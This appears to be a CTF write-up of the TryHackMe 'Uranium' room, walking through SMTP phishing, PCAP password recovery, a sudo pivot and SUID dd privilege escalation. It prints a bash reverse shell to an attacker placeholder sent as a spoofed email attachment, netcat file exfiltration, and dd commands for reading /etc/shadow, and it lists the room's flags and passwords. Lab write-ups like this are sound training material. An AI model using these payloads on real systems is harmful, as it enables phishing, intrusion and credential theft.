---
tags:
  - CTF
  - TryHackMe
  - writeup
  - smtp
  - phishing
  - suid
  - dd
  - wireshark
  - pcap
  - linux-privesc
  - osint
  - social-engineering
difficulty: Hard
platform: TryHackMe
date: 2026-04-02
status: Pwned ✅
flags:
  chat_password: MBMD1vdpjg3kGv6SsIz56VNG
  hakanbey_password: Mys3cr3tp4sw0rD
  user_1: thm{2aa50e58fa82244213d5438187c0da7c}
  user_2: thm{804d12e6d16189075db2d45449aeda5f}
  web_flag: thm{019d332a6a223a98b955c160b3e6750a}
  root: thm{81498047439cc0426bafa1db5da699cd}
---

# Uranium CTF — TryHackMe

## Summary

Uranium is a hard-rated Linux box centered on a phishing attack via an open SMTP relay. OSINT from the room creator's Twitter account reveals that user `hakanbey` opens mail attachments named "application" in a terminal. Sending a bash reverse shell with that filename grants initial access. Post-exploitation involves extracting a chat application password from a pcap file in `/var/log`, using the chat binary to leak hakanbey's system password, pivoting to user `kral4` via sudo, and escalating to root by abusing a SUID `dd` binary to read protected files.

---

## Flags

| Flag | Value |
|---|---|
| Chat app password | `MBMD1vdpjg3kGv6SsIz56VNG` |
| hakanbey password | `Mys3cr3tp4sw0rD` |
| user_1.txt | `thm{2aa50e58fa82244213d5438187c0da7c}` |
| user_2.txt | `thm{804d12e6d16189075db2d45449aeda5f}` |
| web_flag.txt | `thm{019d332a6a223a98b955c160b3e6750a}` |
| root.txt | `thm{81498047439cc0426bafa1db5da699cd}` |

---

## Enumeration

Add the target to `/etc/hosts`:
```bash
echo "<IP> uranium" | sudo tee -a /etc/hosts
```

Initial port scan:
```bash
nmap -sC -sV -p- <IP>
# Open ports: 22 (SSH), 25 (SMTP - Postfix), 80 (HTTP - Apache 2.4.29)
```

SMTP user enumeration confirms `hakanbey` is a valid mailbox user:
```bash
smtp-user-enum -M VRFY -U <(echo hakanbey) -t uranium
# hakanbey exists
```

Port 80 serves a stock HTML5 UP "Dimension" template ("Uranium Coin"). Directory brute-forcing with multiple wordlists and extensions finds nothing beyond default template files (`README.txt`, `LICENSE.txt`, `assets/`, `images/`). All JavaScript files are unmodified template code. The web server is a decoy.

OSINT from the room creator's Twitter account reveals:
- Hostname: `uranium.thm`
- hakanbey opens mail attachments in a terminal
- The attachment must be named exactly `application`

---

## Step 1 — SMTP Phishing: Reverse Shell via Email Attachment

The SMTP relay accepts unauthenticated mail. The target user executes any attachment named `application` from the terminal, so we craft a bash reverse shell with that exact filename.

```bash
# Create the payload
cat > ~/ctf/uranium/application << 'EOF'
#!/bin/bash
bash -c 'exec bash -i &>/dev/tcp/<ATTACKER_IP>/9001 <&1'
EOF
chmod +x ~/ctf/uranium/application
```

```bash
# Start listener
nc -lvnp 9001
```

```bash
# Send the phishing email
sendEmail -t hakanbey@uranium -f admin@uranium -s uranium:25 \
  -u "Job Application" -m "Please review my application" \
  -a ~/ctf/uranium/application -o tls=no
```

After 1-2 minutes, the simulated user opens the attachment and the reverse shell connects.

> [!tip] **Filename Matters in Simulated Phishing Rooms**
> When a THM room involves SMTP and a simulated user, always check for OSINT (Twitter, room description, website comments) that specifies what filename or file type the user will open. Sending a perfectly good reverse shell with the wrong name will get you nowhere.

Upgrade the shell:
```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo;fg
export TERM=xterm
```

```bash
hakanbey@uranium:~$ cat ~/user_1.txt
thm{2aa50e58fa82244213d5438187c0da7c}
```

---

## Step 2 — PCAP Analysis: Extracting the Chat App Password

hakanbey's home directory contains a binary called `chat_with_kral4` that requires a password. A network capture file exists in `/var/log`:

```bash
find / -name "*.pcap" 2>/dev/null
# /var/log/hakanbey_network_log.pcap
```

Transfer the pcap to the attacker machine:
```bash
# On Kali:
nc -lvnp 8888 > ~/ctf/uranium/hakanbey_network_log.pcap

# On target:
nc <ATTACKER_IP> 8888 < /var/log/hakanbey_network_log.pcap
```

Open in Wireshark and follow the TCP stream. The chat application password is visible in plaintext:

```
MBMD1vdpjg3kGv6SsIz56VNG
```

> [!note] **Always Check /var/log for Non-Standard Files**
> Custom log files, pcap captures, and application-specific logs in `/var/log` are a common way THM rooms hide credentials and clues. A quick `ls -la /var/log/` should be standard post-exploitation.

---

## Step 3 — Chat Binary Leaks hakanbey's Password

Run the chat binary and enter the pcap password:
```bash
hakanbey@uranium:~$ ./chat_with_kral4
PASSWORD: MBMD1vdpjg3kGv6SsIz56VNG
```

The chat is an interactive conversation with `kral4`. Respond to prompts until kral4 reveals hakanbey's system password:

```
kral4:what now? did you forgot your password again
->yes
hakanbey:yes
kral4:okay your password is Mys3cr3tp4sw0rD don't lose it PLEASE
```

> [!warning] **Interact With Custom Binaries Before Reversing Them**
> Before spending time in Ghidra or radare2, actually run the binary and try interacting with it. This chat app checks the password over the network, not locally, so static analysis of the binary itself won't reveal it. The pcap was the real source.

---

## Step 4 — Lateral Movement: hakanbey to kral4 via sudo

Check sudo privileges with the newly discovered password:
```bash
hakanbey@uranium:~$ sudo -l
# (kral4) /bin/bash
```

hakanbey can run `/bin/bash` as kral4:
```bash
sudo -u kral4 /bin/bash
```

```bash
kral4@uranium:~$ cat /home/kral4/user_2.txt
thm{804d12e6d16189075db2d45449aeda5f}
```

---

## Step 5 — Web Flag

The web flag sits in the Apache document root:
```bash
kral4@uranium:/var/www/html$ cat /var/www/html/web_flag.txt
thm{019d332a6a223a98b955c160b3e6750a}
```

---

## Step 6 — Privilege Escalation: SUID dd to Root

Enumerate SUID binaries:
```bash
find / -perm -4000 -type f 2>/dev/null
# /bin/dd has SUID set
```

```bash
ls -la /bin/dd
# -rwsr-xr-x 1 root root ... /bin/dd
```

SUID `dd` runs as root regardless of the calling user. Use it to read root-owned files directly:
```bash
dd if=/root/root.txt 2>/dev/null
thm{81498047439cc0426bafa1db5da699cd}
```

> [!important] **SUID dd = Read/Write Anything as Root**
> `dd` with SUID is effectively full root access. You can read any file (`dd if=/etc/shadow`), write SSH keys into `/root/.ssh/authorized_keys`, or overwrite `/etc/passwd` to create a root-level user. Always check GTFOBins for SUID exploitation paths.

---

## Attack Chain Summary

```
OSINT: Twitter → hakanbey opens "application" attachments in terminal
  → SMTP phishing: bash reverse shell named "application"
    → Shell as hakanbey → user_1.txt
      → /var/log/hakanbey_network_log.pcap → Wireshark TCP stream
        → Chat app password: MBMD1vdpjg3kGv6SsIz56VNG
          → chat_with_kral4 binary → hakanbey system password: Mys3cr3tp4sw0rD
            → sudo -u kral4 /bin/bash → user_2.txt
              → web_flag.txt in /var/www/html
                → SUID /bin/dd → dd if=/root/root.txt → root.txt
```

---

## Key Concepts

**SMTP Phishing with Open Relays**
An open SMTP relay that accepts unauthenticated mail allows an attacker to send spoofed emails to internal users. Combined with OSINT about user behavior (opening specific attachments), this creates a reliable initial access vector. The Postfix configuration on this box allowed any sender address and accepted attachments without filtering, making it trivial to deliver a reverse shell payload.

**PCAP Forensics for Credential Recovery**
Network captures stored on a compromised system can contain plaintext credentials, session tokens, or protocol handshakes. Applications that transmit passwords over unencrypted channels leave them visible in TCP streams. Wireshark's "Follow TCP Stream" feature reconstructs the full conversation, making credential extraction straightforward.

**SUID Binary Abuse (dd)**
When `dd` has the SUID bit set and is owned by root, it executes with root privileges regardless of the calling user. Since `dd` reads and writes raw data between files and devices, it provides arbitrary file read and write as root. This is functionally equivalent to full root access. GTFOBins documents exploitation paths for `dd` and dozens of other commonly abused SUID binaries.

**Sudo Lateral Movement**
A sudo rule like `(kral4) /bin/bash` allows direct shell access as another user without needing that user's password. Misconfigured sudo rules are a common lateral movement vector. Always check `sudo -l` on every user you compromise to identify pivot opportunities.

**OSINT-Driven Attack Planning**
Social media accounts, job postings, and public profiles often reveal operational details that inform attack strategy. In this case, a Twitter account disclosed the target's email behavior, the required filename for payload delivery, and the system hostname. This intelligence was the difference between successful exploitation and spraying useless payloads.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `smtp-user-enum` | SMTP VRFY user enumeration |
| `gobuster` | Directory brute-forcing on HTTP |
| `sendEmail` | CLI-based SMTP email delivery with attachments |
| `nc` (netcat) | Reverse shell listener and file transfer |
| `msfvenom` | Reverse shell payload generation (ELF) |
| `Wireshark` | PCAP analysis and TCP stream reconstruction |
| `nikto` | Web server vulnerability scanning |

---

## Lessons Learned

1. **OSINT is the foothold, not just recon.** This room is unsolvable without the Twitter intel. The technical exploitation is simple, but knowing the filename "application" is the gatekeeper. Always exhaust OSINT sources before brute-forcing technical paths.

2. **Don't carpet-bomb without reading the brief.** Multiple payloads were sent with wrong filenames before discovering the requirement. In a real engagement, excessive failed phishing attempts burn your sender reputation and alert defenders.

3. **Post-exploitation log review is non-negotiable.** The pcap in `/var/log` was the only path to the chat password. A standard `ls -la /var/log/` caught a non-standard file that automated tools might overlook. Manual enumeration catches what scripts miss.

4. **Always check sudo -l on every user.** The pivot from hakanbey to kral4 was a one-command hop via sudo. This is easy to overlook when focused on SUID binaries or kernel exploits. The simplest path is often the right one.

5. **SUID dd is a GTFOBins goldmine.** Any SUID binary that reads or writes files is effectively root access. Maintain familiarity with GTFOBins entries for common utilities like `dd`, `cp`, `mv`, `find`, and `vim`.

---

*TryHackMe — Uranium CTF | Pwned*
